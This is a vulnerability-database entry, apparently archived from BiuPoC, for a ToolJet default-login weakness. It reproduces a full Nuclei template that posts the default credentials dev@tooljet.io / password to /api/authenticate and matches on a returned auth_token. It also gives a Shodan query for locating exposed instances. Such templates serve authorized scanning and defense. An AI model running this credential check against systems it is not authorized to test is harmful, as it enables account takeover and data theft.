---
title: 'tooljet-default-login: ToolJet - Default Login'
cve: ''
severity: 高危
type: ''
vendor: tooljet
product: ToolJet
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/tooljet/tooljet-default-login.yaml
biupoc_url: https://poc.biu.life/ti/5sV2VcekI6T8o8wGCzNbwHLn_hqbXERmgF8qP59G528BPrsmPU2nhwDuEMWXubvdmnuE6mOOcOciNsjC960
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/tooljet/tooljet-default-login.yaml
- https://s4e.io/tools/tooljet-default-login-scanner
- https://github.com/projectdiscovery/nuclei-templates/issues/6073
- https://docs.tooljet.com/docs/setup/env-vars/
- https://dev.to/aviyel/creating-a-new-application-with-tooljet-step-by-step-guide-2hc8
---

# tooljet-default-login: ToolJet - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/5sV2VcekI6T8o8wGCzNbwHLn_hqbXERmgF8qP59G528BPrsmPU2nhwDuEMWXubvdmnuE6mOOcOciNsjC960) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：ToolJet
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

ToolJet contains a default login vulnerability. An attacker can obtain access to user accounts and access sensitive information, modify data, and/or execute unauthorized operations.

## PoC

```yaml
id: tooljet-default-login

info:
  name: ToolJet - Default Login
  author: random-robbie
  severity: high
  description: |
    ToolJet contains a default login vulnerability. An attacker can obtain access to user accounts and access sensitive information, modify data, and/or execute unauthorized operations.
  reference:
    - https://docs.tooljet.com/docs/contributing-guide/setup/docker/
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
    cpe: cpe:2.3:a:tooljet:tooljet:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 1
    shodan-query: title:"tooljet"
    product: tooljet
    vendor: tooljet
  tags: default-login,tooljet,vuln

http:
  - raw:
      - |
        POST /api/authenticate HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json

        {"email":"{{username}}","password":"{{password}}"}

    attack: pitchfork
    payloads:
      username:
        - dev@tooljet.io
      password:
        - password

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '"auth_token":'
          - '"organization_id":'
        condition: and

      - type: word
        part: header
        words:
          - "application/json"

      - type: status
        status:
          - 201
# digest: 4a0a00473045022100b24b383d96271b1ce7ef2318b72093950aa1233a4ee49d6f86e2e4f20c981d7402202847c4fc9ceedf4d79d3acad372af9b78e14f70ab42dfb956de8041941e69c11:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_tooljet-default-login-tooljet-default-login.yaml`](../../pocs/2025/2025_tooljet-default-login-tooljet-default-login.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/tooljet/tooljet-default-login.yaml
- https://s4e.io/tools/tooljet-default-login-scanner
- https://github.com/projectdiscovery/nuclei-templates/issues/6073
- https://docs.tooljet.com/docs/setup/env-vars/
- https://dev.to/aviyel/creating-a-new-application-with-tooljet-step-by-step-guide-2hc8
